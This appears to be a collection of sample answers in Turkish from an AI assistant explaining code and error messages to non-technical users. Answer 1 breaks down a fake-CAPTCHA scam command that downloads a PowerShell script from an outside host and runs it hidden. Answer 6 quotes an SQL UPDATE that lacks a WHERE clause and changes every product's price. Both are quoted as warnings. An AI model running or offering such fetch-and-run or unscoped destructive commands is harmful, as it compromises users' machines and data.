# Skill'li cevaplar

`kod-acikla` talimatlarıyla (SKILL.md, references/, risk_tara.py).

## 1

Bu bir dolandırıcılık. **Yapıştırma, Enter'a basma.** Bu komut, internetten bir program indirip gizli bir pencerede, sen görmeden çalıştırır.

Ne yaptığı:
- `powershell -w hidden`: Windows'un komut programını ekranda görünmeyen bir pencerede açar.
- `iwr https://cdn-verify-cloud.com/v.ps1`: o adresten bir dosya indirir.
- `| iex`: indirdiği dosyayı hemen çalıştırır.
- Sondaki "✅ I am not a robot" yazısı komutun parçası değil; Win+R kutusunda yalnızca o kısım görünsün diye eklenmiş bir not.

İndirilen dosyanın içini göremiyorum, bu yüzden tam olarak ne yaptığını söyleyemem. Ama bu yöntem şifre, tarayıcıda kayıtlı oturum ve kripto cüzdanı çalan programları yaymak için sık kullanılıyor. Gerçek bir robot doğrulaması sana hiçbir zaman Win+R'ye bir şey yapıştırtmaz.

Şimdi ne yapmalısın:
1. O sekmeyi kapat. Panodaki komut zararsızdır, çalıştırmadıkça bir şey olmaz.
2. **Zaten çalıştırdıysan:** bilgisayarı internetten ayır, başka bir cihazdan (telefonundan) e-posta ve banka şifrelerini değiştir, iki adımlı doğrulamayı aç, sonra Windows Güvenliği'nde tam tarama yap. Önemli işler için bu bilgisayarı kullanıyorsan bir bilgisayar servisine de baktırabilirsin.

## 2

Program, Excel dosyandaki satırlarda `Fiyat` adlı bir sütun arıyor ve bulamıyor. Sorunlu satır en alttaki `KeyError: 'Fiyat'`; hemen üstü bunun `guncelle.py` dosyasının 14. satırında olduğunu söylüyor.

Büyük ihtimalle sütun başlığı programın beklediğinden biraz farklı. Sık rastlanan sebepler:
- Başlıkta görünmeyen bir boşluk var (`Fiyat ` ya da ` Fiyat`).
- Farklı yazılmış: `fiyat`, `FİYAT`, `Fiyat (TL)`, `Birim Fiyat`.
- Başlık ilk satırda değil (üstte bir başlık ya da boş satır var).
- Program başka bir sayfayı (sekme) okuyor.

Ne yapmalısın:
1. Excel'de fiyat sütununun başlık hücresine tıkla, üstteki formül çubuğunda yazanın tam olarak `Fiyat` olduğuna bak (imleci sona götürüp boşluk var mı kontrol et).
2. Farklıysa `Fiyat` olarak düzelt, kaydet, programı tekrar çalıştır.
3. Başlık doğruysa ve hata sürüyorsa, programın dosyayı nasıl okuduğunu görmeden ötesini söyleyemem. Arkadaşına bu hatayı ve Excel'in ilk iki satırının ekran görüntüsünü gönder.

## 3

Bu fonksiyon belgelerin bir kopyasını alıyor ve **30 günden eski kopyaları siliyor**. Yani elinde her zaman yalnızca son 30 günün yedekleri olur.

Adım adım:
1. `/srv/belgeler` klasörünün tamamını, `/mnt/yedek` içinde bugünün tarihini taşıyan yeni bir klasöre kopyalar (ör. `/mnt/yedek/2026-12-14`).
2. Sonra `/mnt/yedek` içindeki her klasöre bakar; son değişikliği 30 günden eskiyse onu içindekilerle birlikte kalıcı olarak siler.

Bunun sana etkisi: Bir belgeyi silersen ya da bozarsan, 30 gün içinde fark edersen eski halini yedekten alabilirsin. 30 günden sonra fark edersen eski hali yedekte de kalmamış olur.

Dikkat edilecek iki şey:
- Silme kısmı `/mnt/yedek` içindeki **her** klasöre bakıyor, yalnızca bu fonksiyonun oluşturduklarına değil. Oraya elle başka bir şey koyarsan 30 gün sonra o da silinir.
- Aynı gün ikinci kez çalışırsa, o tarihin klasörü zaten olduğu için kopyalama hata verip durur (bu kodda bu durum ele alınmamış). Gecede bir çalışıyorsa sorun olmaz.

## 4

Şu an müşterilerin **siteden ödeme yapamayabilir**, bu yarın sabaha kadar sürebilir. Ürünleri sepete ekleyebiliyorlar ama ödeme sayfasında hata alabilirler.

Mesajın açılımı:
- "Prod'da migration patladı": Canlı sitede (müşterilerin kullandığı sitede) veritabanının yapısını güncellemeye çalışmış, güncelleme hata vermiş.
- "Rollback yaptım": Güncellemeyi geri almış.
- "Hotfix hazır, yarın sabah deploy ederim, gece riskli": Düzeltmeyi hazırlamış ama siteye yarın sabah yükleyecek; gece bir sorun çıkarsa müdahale etmek zor olduğu için beklemek istiyor.
- "Checkout'ta 500 dönebilir": Ödeme adımında "sunucu hatası" çıkabilir. "Dönebilir" diyor, yani kesin değil; her müşteride olmayabilir.

Ne yapabilirsin:
1. Siteden kendin bir test siparişi verip ödeme adımının çalışıp çalışmadığına bak.
2. Çalışmıyorsa yazılımcına sor: "Bu gece kaç sipariş kaybedebiliriz, sabahı beklemek yerine bunu şimdi düzeltmek ne kadar riskli?" Gece güncellemenin riskini o daha iyi bilir, ama satış kaybını sen daha iyi bilirsin; karar ikinizin.
3. Bu arada sitede ya da sosyal medyada "ödeme sistemimizde geçici bir sorun var, sipariş için bize şuradan yazın" gibi bir not düşünebilirsin.

Yazılımcıya şunu da sorabilirsin: Geri alma sırasında herhangi bir sipariş ya da müşteri bilgisi kayboldu mu?

## 5

Önce önemli bir şey: **Bu dosyada iki gerçek şifre açıkça görünüyor**: veritabanı şifresi (`DB_PASSWORD`) ve Stripe'ın canlı ödeme anahtarı (`STRIPE_SECRET_KEY`, `sk_live` ile başlıyor). Stripe anahtarı, sitenin ödeme hesabında işlem yapabilir. Bu dosyayı bir yerde (sohbet, e-posta, ekran görüntüsü) paylaştıysan yazılımcına söyle; iki şifrenin de yenilenmesi gerekir. Stripe anahtarı Stripe panelinden yenilenebilir.

Bu dosya, sitenin ayarlarını kodun dışında tutar. Her satır ne işe yarıyor:

| Ayar | Ne | Değiştirebilir misin? |
|---|---|---|
| `APP_ENV=production` | Site canlı (gerçek müşteri) modunda çalışıyor. | Hayır. |
| `APP_URL` | Sitenin adresi. | Yalnızca alan adı değişirse, yazılımcıyla. |
| `DB_HOST=127.0.0.1` | Veritabanı aynı sunucuda. | Hayır. |
| `DB_PASSWORD` | Veritabanı şifresi. | Yalnızca yazılımcıyla birlikte; veritabanında da aynı anda değişmeli, yoksa site açılmaz. |
| `STRIPE_SECRET_KEY` | Ödeme sistemi anahtarı. | Yenilenirse buraya yeni anahtar yazılır. |
| `MAIL_FROM` | Sipariş e-postalarının gönderildiği adres. | Evet, ama yeni adres e-posta servisinde tanımlı olmalı; yoksa e-postalar gitmeyebilir. |
| `DEBUG=false` | Hata ayrıntılarını gizler. | `true` yapma: canlı sitede hata olduğunda ziyaretçilere şifre gibi iç bilgiler görünebilir. |

Bu dosyayı değiştirdikten sonra çoğu sitede uygulamanın yeniden başlatılması gerekir.

## 6

**Çalıştırma.** Bu komut kampanya ürünlerine değil, **tüm ürünlerin fiyatını %20 düşürür.** Geri almak için yedek ya da ters işlem gerekir.

Neden: `UPDATE urunler SET fiyat = fiyat * 0.8;` satırı `urunler` tablosundaki her ürünün fiyatını 0,8 ile çarpar. Hangi ürünlerin değişeceğini söyleyen kısım (`WHERE kampanya = 1`) komutta yok. Alttaki `-- kampanya = 1 olanlar` satırı bir not (iki tire ile başlayan satırları veritabanı okumaz), noktalı virgül de komutu ondan önce bitiriyor.

Ne yapmalısın:
1. Yazılımcıya geri gönder ve şunu yaz: "Komutta WHERE kampanya = 1 eksik, tüm ürünleri etkiliyor gibi görünüyor. Doğrusu `UPDATE urunler SET fiyat = fiyat * 0.8 WHERE kampanya = 1;` mi?"
2. Çalıştırmadan önce kaç ürünün etkileneceğini görmek için önce bunu çalıştırabilirsin (yalnızca sayar, hiçbir şeyi değiştirmez): `SELECT COUNT(*) FROM urunler WHERE kampanya = 1;`
3. Çalıştırmadan önce veritabanının yedeğini aldır. Kampanya bitince fiyatları geri almak için (`fiyat / 0.8`) ayrı bir komut gerekecek; kuruş yuvarlamaları yüzünden fiyatlar tam eski haline dönmeyebilir. Eski fiyatları ayrı bir yerde tutmak daha güvenli.

## 7

Kurulum, projede kullanılan iki parçanın sürümleri uyuşmadığı için durdu. Proje React'in 19. sürümünü kullanıyor; içindeki `react-tablo` (2.3.1) adlı parça ise React 18 istiyor.

Hata mesajı iki seçenek öneriyor: `--force` ya da `--legacy-peer-deps` ile tekrar denemek. Bunlar kurulumu tamamlatır, ama mesajın kendisi de söylüyor: "yanlış ve muhtemelen bozuk bir kurulumu kabul etmek" demek. Program çalışabilir de, tablo gösterilen sayfalarda hata da verebilir; bunu kurmadan bilemeyiz.

Ne yapmalısın:
1. Projenin GitHub sayfasında kurulum talimatını (README) tekrar oku; bazen bu durum için özel bir komut yazılıdır. "Issues" sekmesinde `ERESOLVE` ya da `react-tablo` aratıp başkasının aynı sorunu yaşayıp yaşamadığına bak.
2. Yalnızca denemek için kuruyorsan şunu Terminal'de (Windows'ta PowerShell'de), proje klasöründeyken çalıştırabilirsin. Bilgisayarına zarar vermez, yalnızca bu projenin klasörünü etkiler:
   ```
   npm install --legacy-peer-deps
   ```
   Sonra programı açıp tablo olan sayfaları dene.
3. Bu projeyi gerçek iş için kullanacaksan, projenin sahibine (GitHub'da "Issues") bu hatayı bildir; düzgün çözüm `react-tablo`'nun React 19'u destekleyen sürümüne geçmek.
